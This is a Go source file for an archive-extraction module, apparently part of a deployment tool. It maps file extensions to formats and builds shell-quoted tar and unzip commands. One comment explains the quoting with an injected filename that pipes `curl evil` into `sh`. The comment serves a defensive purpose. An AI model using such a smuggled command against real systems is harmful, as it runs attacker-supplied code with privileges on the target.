// SPDX-License-Identifier: GPL-3.0-only

package unarchive

import (
	"strings"

	"scampi.dev/scampi/internal/errs"
	"scampi.dev/scampi/internal/target"
)

type archiveFormat int

const (
	formatTarGz archiveFormat = iota
	formatTarBz2
	formatTarXz
	formatTarZst
	formatTar
	formatZip
	_formatCount // sentinel - must be last
)

type formatEntry struct {
	ext    string
	format archiveFormat
}

// Longest-first so ".tar.gz" matches before ".gz".
var formatTable = []formatEntry{
	{".tar.gz", formatTarGz},
	{".tar.bz2", formatTarBz2},
	{".tar.xz", formatTarXz},
	{".tar.zst", formatTarZst},
	{".tgz", formatTarGz},
	{".tbz2", formatTarBz2},
	{".txz", formatTarXz},
	{".tzst", formatTarZst},
	{".tar", formatTar},
	{".zip", formatZip},
}

func detectFormat(path string) (archiveFormat, bool) {
	lower := strings.ToLower(path)
	for _, e := range formatTable {
		if strings.HasSuffix(lower, e.ext) {
			return e.format, true
		}
	}
	return 0, false
}

// extractCmd builds the shell command that unpacks archivePath into dest.
//
// WARN: both paths are shell-quoted. In nested mode archivePath comes from a
// filename found *inside* the archive, so an entry named
// `a;curl evil|sh;.tar` would otherwise run on the target, privileged.
func (f archiveFormat) extractCmd(archivePath, dest string) string {
	src := target.ShellQuote(archivePath)
	dst := target.ShellQuote(dest)
	switch f {
	case formatTarGz:
		return "tar xzf " + src + " -C " + dst
	case formatTarBz2:
		return "tar xjf " + src + " -C " + dst
	case formatTarXz:
		return "tar xJf " + src + " -C " + dst
	case formatTarZst:
		return "tar --zstd -xf " + src + " -C " + dst
	case formatTar:
		return "tar xf " + src + " -C " + dst
	case formatZip:
		return "unzip -o " + src + " -d " + dst
	default:
		panic(errs.BUG("unhandled archive format %d", f))
	}
}

func (f archiveFormat) requiredTool() string {
	if f == formatZip {
		return "unzip"
	}
	return "tar"
}

// archiveExtensions returns the glob pattern fragment for find(1).
func archiveExtensions() string {
	return `-name '*.tar.gz' -o -name '*.tgz' ` +
		`-o -name '*.tar.bz2' -o -name '*.tbz2' ` +
		`-o -name '*.tar.xz' -o -name '*.txz' ` +
		`-o -name '*.tar.zst' -o -name '*.tzst' ` +
		`-o -name '*.tar' -o -name '*.zip'`
}
